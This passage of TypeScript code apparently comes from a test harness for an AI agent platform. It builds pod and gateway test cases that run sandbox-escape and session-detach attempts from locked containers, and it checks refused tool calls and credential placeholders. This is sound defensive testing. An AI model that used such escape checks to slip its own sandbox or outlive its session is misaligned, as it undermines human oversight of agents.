  if (installs && profiles.setup) {
    // The gate's network has no route out: the step reads the files the script fetched, and checks them as ever.
    const fetch = dockerEnv(job, secret, id, initContainer(job, FETCH_TOOLS_CONTAINER));
    await writeFile(join(out, 'fetch-args'), argsFile([...fetch, '-e', 'AGENTDESK_TOOLS_LOCAL_DIR=/tools']));
  }
  await writeGateway(out, {
    job,
    secret,
    id,
    accesses,
    always: [
      ...alwaysReachable([{ partKey, access, via: 'broker' }], run),
      ...(Object.values(levels).includes('none')
        ? [{ host: ALLOWED_HOST, port: 443, paths: ['/**'], via: 'direct' as const }]
        : []),
    ],
  });
  if (outside.length > 0) {
    await writeFile(join(out, 'outside.tsv'), outside.join(''));
    await writeFile(join(out, 'collect-key'), stored.grant.collectKey ?? '');
  }
  const other = await createRunCa({ clock: { now: () => new Date() }, validForMs: 3_600_000 });
  await writeFile(join(out, 'other-ca.pem'), other.certPem);
  await writeFile(join(out, 'escape.sh'), ESCAPE_SCRIPT);
  await writeFile(join(out, 'tools.sh'), toolScript(tools));
  await writeFile(join(out, 'ca.sh'), CA_SCRIPT);
  await writeFile(join(out, 'leave.sh'), leaveScript(!profiles.setup));
  const read = gateCase.commands.issue_read;
  if (read) {
    await writeFile(join(out, 'read.sh'), `${read.run}\n`);
    await writeFile(join(out, 'expect'), read.expect);
  }

  // The escape list runs in the locked containers only: a Full one never calls the blocked site.
  const places = [...(profiles.setup ? ['setup'] : []), ...(profiles.agent ? AGENT_PLACES : [])];
  const otherProfile = OTHER_PROFILE_ATTEMPTS.filter((name) => name !== 'setup-proxy-key' || !profiles.setup);
  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    locked: held,
    commands: [
      ...commands.map(([name]) => name),
      ...outside.map((line) => line.split('\t')[0] ?? ''),
      ...tools.map(([name]) => name),
      'ca_setup',
      'ca_agent',
      ...places.flatMap((where) => ESCAPE_ATTEMPTS.map((name) => `escape_${where}_${name}`)),
      ...(profiles.agent
        ? [
            ...AGENT_PLACES.flatMap((where) => otherProfile.map((name) => `escape_${where}_${name}`)),
            `escape_terminal_${DETACH_ATTEMPT}`,
          ]
        : []),
      ...(read ? LOCKED_SHELLS : []),
    ],
    expectedRefusals: gateCase.expectedRefusals ?? [],
  };
  await writeCase(out, meta, [stored.grant]);
  return { id, phase: 'locked', dir };
}

export interface BuildAgentCaseInput {
  plugin: string;
  gateCase: AgentGateCase;
  pkg: AgentPackage;
  stateDir: string;
  /** Build it behind the gateway, at Limited. `repos`: the hosts of the repositories the spec serves. */
  locked?: { repos: string[] };
}

const PHASES = ['start', 'resume'] as const;

/** An agent case: the run Job that starts a session and the one that resumes it, each as the worker would build it. */
export async function buildAgentCase(o: BuildAgentCaseInput): Promise<BuiltCase[]> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}${o.locked ? '--locked' : ''}`;
  // The repository the pod clones stands for the run's own; the others, such as a plugin marketplace, take a rule.
  const lockedRules = [...new Set((o.locked?.repos ?? []).map((h) => h.replace(/:\d+$/, '')))].filter(
    (host) => host !== GATE_REPO.host,
  );
  const runtime = o.pkg.create(deps(gateCase.config));
  const type = gateCase.method as AgentCredentialType;
  const baseUrl = gateCase.run.baseUrl ?? null;
  const credential = { type, value: gateCase.credential.value ?? '' };
  const access = parsePodAccess(runtime.podAccess?.({ credential, baseUrl }) ?? null);
  if (access === null) throw new Error(`${id}: the agent declared no pod access`);
  const envKey = runtime.credentialEnv(type);
  const noRepo = { repoPath: null, ticketRef: null, boardPath: null };
  const { commands } = gateCase;
  const { sign_in_and_turn: signIn, tool_call: toolCall, resume_turn: resumeTurn, plugin_install } = commands;

  const built: BuiltCase[] = [];
  const grants: Grant[] = [];
  for (const phase of PHASES) {
    // A resumed pod gets a new grant: new placeholders, proxy key and CA, on the same volume.
    const compiled = compileGrant({ parts: [{ partKey: 'agent', access }], run: noRepo });
    const stored = await writeGrant({ compiled, subject: 'run', stateDir: o.stateDir });
    grants.push(stored.grant);
    // A credential reaches the pod as the agent's variable holding a placeholder, or as a filled template (a sign-in
    // file). Both go in the run Secret.
    const keyed = envKey === null ? undefined : compiled.env.find((e) => e.name === envKey);
    if (envKey !== null && keyed === undefined) {
      throw new Error(`${id}: the pod access names another variable than ${envKey}`);
    }
    const credentialEnv = [...(keyed ? [keyed] : []), ...compiled.secretEnv];
    if (credentialEnv.length === 0) throw new Error(`${id}: nothing carries the credential into the pod`);
    const secret: Record<string, string> = {
      [REPO_URL_KEY]: `https://${GATE_REPO.host}/${GATE_REPO.path}.git`,
      [WORKSPACE_TOKEN_KEY]: newPlaceholder(),
      ...Object.fromEntries(credentialEnv.map((e) => [e.name, e.value])),
      ...stored.secret,
    };
    const input: RunJobInput = {
      runId: stored.subjectId,
      orgId: stored.orgId,
      projectId: stored.projectId,
      image: 'runner',
      prompt: signIn.run,
      checkoutRef: 'main',
      credentialEnvKeys: credentialEnv.map((e) => e.name),
      gitUsername: GATE_REPO.username,
      gitHost: GATE_REPO.host,
      cliTokenEnvName: 'GATE_TOKEN',
      // As the worker does for a run whose comment ids are not collected: an agent case has no code host to collect.
      commentCommands: REFUSAL_PROBE.commands,
      // And for one whose change request links are not collected.
      changeRequestCommands: REFUSAL_PROBE.changeRequestCommands,
      reportCreatedChangeRequests: true,
      maxTurns: null,
      agentEnv: [
        ...(compiled.env.length > 0
          ? [{ name: 'AGENTDESK_CREDENTIAL_ENV', value: compiled.env.map((e) => e.name).join(',') }]
          : []),
        // A sign-in file is written again only when its version changes.
        ...(compiled.secretEnv.length > 0 ? [{ name: 'AGENT_CREDENTIAL_VERSION', value: 'gate-1' }] : []),
        ...runtime.launchEnv({ model: gateCase.run.model ?? '', baseUrl, effort: null, credentialType: type }),
      ],
      deadlineSeconds: SETUP_SECONDS,
      resume: phase === 'resume',
      ...(phase === 'resume' ? { resumeNote: resumeTurn.run } : {}),
      botName: 'agentdesk',
      botEmail: 'agentdesk@example.test',
      author: { name: AUTHORIZED_BY, email: `${AUTHORIZED_BY}@example.test`, authorizedBy: AUTHORIZED_BY },
      setupTimeoutSeconds: SETUP_SECONDS,
      setupScript: null,
      pod: POD,
      broker: {
        placeholderEnv: [...compiled.env.filter((e) => e.name !== envKey), ...compiled.vars],
        hosts: grantHosts(compiled.routes),
        allowCidrs: ALLOW_CIDRS,
      },
    };
    // An agent case has no setup script, so only the agent container can be locked.
    const locked = { allowCidrs: ALLOW_CIDRS.join(','), profiles: { agent: 'agent' as const } };
    const job = buildRunJob(o.locked ? { ...input, locked } : input);
    const args = [...dockerEnv(job, secret, id), ...sharedArgs(o.locked ? 'agent' : undefined)];
    // The endpoint guard's own test seam: fake custom hosts resolve to loopback, which it rightly refuses.
    args.push('-e', `AGENTDESK_GUARD_RESOLVE=${JSON.stringify({ '*': ['93.184.216.34'] })}`);
    const dir = join('cases', id, phase);
    await writePod(join(o.stateDir, dir), args, secret);
    if (o.locked) {
      await writeGateway(join(o.stateDir, dir), {
        job,
        secret,
        id,
        accesses: { agent: { level: 'limited', allowedRules: lockedRules, allowPackageManagers: false } },
        always: [
          ...alwaysReachable([{ partKey: 'agent', access, via: 'broker' }], noRepo),
          { host: GATE_REPO.host, port: 443, paths: ['/**'], via: 'direct' },
        ],
      });
    }
    built.push({ id, phase: o.locked ? `locked-${phase}` : phase, dir });
  }

  const evidence: NonNullable<CaseMeta['evidence']> = {
    sign_in_and_turn: { where: 'start', text: signIn.expect },
    tool_call: { where: 'requests', text: toolCall.expect },
    resume_turn: { where: 'resume', text: resumeTurn.expect },
    ...(plugin_install ? { plugin_install: { where: 'start' as const, text: plugin_install.expect } } : {}),
    // A refused call shows in what the CLI sends the model next: the hook's reason, and no file.
    ...(commands.refused_call
      ? { refused_call: { where: 'requests' as const, text: commands.refused_call.expect } }
      : {}),
    ...(commands.refused_call_not_run
      ? { refused_call_not_run: { where: 'requests' as const, text: commands.refused_call_not_run.expect } }
      : {}),
    ...(commands.visible_comment_call
      ? { visible_comment_call: { where: 'requests' as const, text: commands.visible_comment_call.expect } }
      : {}),
    ...(commands.refused_create
      ? { refused_create: { where: 'requests' as const, text: commands.refused_create.expect } }
      : {}),
    ...(commands.refused_create_not_run
      ? { refused_create_not_run: { where: 'requests' as const, text: commands.refused_create_not_run.expect } }
      : {}),
    // The hook's report goes to the pod's log, not to the model.
    ...(commands.reported_create
      ? { reported_create: { where: 'start' as const, text: commands.reported_create.expect } }
      : {}),
    // The broker answers a refresh itself, so its own log is the proof.
    ...(commands.refresh_answered ? { refresh_answered: { where: 'answered' as const, text: '' } } : {}),
  };
  const [first, ...rest] = grants;
  if (first === undefined) throw new Error(`${id}: no phase was built`);
  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    commands: Object.keys(evidence),
    expectedRefusals: gateCase.expectedRefusals ?? [],
    evidence,
    ...(o.locked ? { locked: ['agent'] as const } : {}),
  };
  await writeCase(join(o.stateDir, 'cases', id), meta, [first, ...rest]);
  return built;
}

export interface BuildEmptyAgentCaseInput {
  plugin: string;
  gateCase: EmptyGateCase;
  pkg: AgentPackage;
  stateDir: string;
}

const CREDENTIAL_TYPES: AgentCredentialType[] = ['api_key', 'oauth_token', 'auth_json'];

/**
 * An agent with no credential: the worker compiles no agent part, so there is no pod to run. What can go wrong is the
 * agent's own launch env naming a credential variable, or the config that reads one.
 */
export async function buildEmptyAgentCase(o: BuildEmptyAgentCaseInput): Promise<BuiltCase> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}`;
  const runtime = o.pkg.create(deps(gateCase.config));
  const env = runtime.launchEnv({
    model: gateCase.run.model ?? '',
    baseUrl: gateCase.run.baseUrl ?? null,
    effort: null,
    credentialType: null,
  });
  const keys = CREDENTIAL_TYPES.map((type) => runtime.credentialEnv(type)).filter((k) => k !== null);
  const named = env.find((e) => keys.some((k) => e.name === k || e.value.includes(k)));
  if (named) throw new Error(`${id}: with no credential the pod env names one in ${named.name}`);

  const compiled = compileGrant({ parts: [], run: { repoPath: null, ticketRef: null, boardPath: null } });
  const stored = await writeGrant({ compiled, subject: 'run', stateDir: o.stateDir });
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  const args = env.flatMap((e) => ['-e', `${e.name}=${e.value}`]);
  await writePod(out, args, stored.secret);
  await writeCase(
    out,
    { id, plugin: o.plugin, caseName: gateCase.name, commands: [], expectedRefusals: [], evidence: {} },
    [stored.grant],
  );
  return { id, phase: 'none', dir };
}
